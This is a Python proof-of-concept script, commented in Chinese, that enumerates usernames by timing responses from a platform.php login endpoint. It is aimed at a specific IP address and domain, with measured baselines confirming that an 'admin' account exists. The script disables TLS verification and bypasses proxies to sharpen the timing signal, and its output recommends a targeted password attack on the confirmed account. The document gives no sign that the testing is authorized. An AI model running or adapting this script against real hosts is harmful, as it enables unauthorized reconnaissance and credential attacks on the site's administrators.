#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
platform.php 登录接口 —— 响应时延侧信道用户名枚举（poc）

【原理】
登录 POST 对「已存在用户」与「不存在用户」返回完全相同的失败响应
（200 / 同一错误文案 / 同一长度），但存在用户会走口令哈希校验分支
（bcrypt/argon 类慢算法），时延显著升高；不存在用户快速失败。
两者构成仅凭时延即可区分的「用户名存在性 oracle」，无需任何凭据，
枚举出平台管理员用户名（admin 已确认存在）后可实施定向口令攻击。

【前置条件】
- 目标 443 可达；按 IP 直连时 Host 头必须携带绑定域名（虚拟主机路由）；
- 每次请求先 GET /platform.php 建立会话取 cookie（tg_platform），
  否则登录 POST 走不到同一分支；
- 本地有拦截代理（mitmproxy 等）502 时用 requests trust_env=False 直连，
  curl 加 --noproxy '*'，否则代理抖动会把时延差抹平；
- 无需任何凭据。

【实测基线 2026-11-04】（直连 137.220.221.13，Host: 目标域名，各 4 次，间隔 >=0.8s）
- admin（存在）        : 0.90 / 0.93 / 0.89 / 0.88 s，中位 0.895s
- 随机 12 位用户名（不存在）: 0.58 / 0.57 / 0.59 / 0.59 s，中位 0.585s
- 两组响应体完全一致：HTTP 200 / 2107B / 同一“管理员账号或密码错误”文案

【判据】
- 成立：两组中位数差 >= 0.2s 且采样区间不重叠（实测差 0.31s，4/4 非重叠）；
- 证伪：换另一个确认存在的账号时延不升高，或已知账号多次出现
  0.55~0.60s 区间采样，则该 oracle 不成立（无哈希分支或算法过快）。

【失败常见原因】
- 请求走了系统/本地代理（502 或抖动）→ trust_env=False / --noproxy '*'；
- 不带 Host 头 → 打到默认站点，行为完全不同；
- 未先 GET 会话 cookie → 登录 POST 被拒或走不同分支；
- 复用连接吞掉建连抖动 → 每次请求新建 Session（本脚本如此），采样 >= 4 轮；
- 目标负载抖动大 → 加大采样轮数与间隔，用中位数而非均值判定。
"""

import argparse
import random
import statistics
import string
import time

import requests


def new_session(url: str, host: str) -> requests.Session:
    """每个请求新建会话：直连（绕代理）+ Host 虚拟主机 + GET 建立会话 cookie。"""
    s = requests.Session()
    s.trust_env = False          # 关键：绕开本地/系统代理，防 502 与抖动
    s.verify = False
    s.headers["Host"] = host     # 直连 IP 必需的虚拟主机路由
    s.headers["User-Agent"] = ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                               "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36")
    r = s.get(url, timeout=15)
    assert r.status_code == 200, f"baseline GET {url} -> {r.status_code}"
    return s


def timed_login(s, url, username, password):
    t0 = time.time()
    r = s.post(url, data={"username": username, "password": password},
               timeout=20, allow_redirects=False)
    return time.time() - t0, r.status_code, len(r.content)


def main():
    ap = argparse.ArgumentParser(description="platform.php login timing username enumeration")
    ap.add_argument("--url", default="https://137.220.221.13/platform.php")
    ap.add_argument("--host", default="mijingbot.top", help="Host 头（虚拟主机域名）")
    ap.add_argument("--known", default="admin", help="待确认存在性的用户名")
    ap.add_argument("--n", type=int, default=4, help="每组采样次数")
    ap.add_argument("--password", default="zzq_badpw_9", help="统一错误口令")
    ap.add_argument("--gap", type=float, default=0.8, help="请求间隔秒")
    a = ap.parse_args()

    decoy = "".join(random.choices(string.ascii_lowercase, k=12))  # 随机不存在对照组
    plan = [(a.known, "exists?"), (decoy, "absent")]
    samples = {"exists?": [], "absent": []}

    for name, bucket in plan:
        for _ in range(a.n):
            s = new_session(a.url, a.host)
            dt, code, blen = timed_login(s, a.url, name, a.password)
            samples[bucket].append(dt)
            print(f"{name:>20}  {dt:5.2f}s  http {code}  {blen}B")
            time.sleep(a.gap)

    m1 = statistics.median(samples["exists?"])
    m0 = statistics.median(samples["absent"])
    print(f"\nmedian: exists={m1:.3f}s absent={m0:.3f}s diff={m1 - m0:+.3f}s")
    if m1 - m0 >= 0.2:
        print(f"[+] '{a.known}' likely EXISTS -> 可对其发起定向口令攻击")
    else:
        print("[-] 时延无可区分差异，不能下结论（见文件头证伪条件）")


if __name__ == "__main__":
    main()
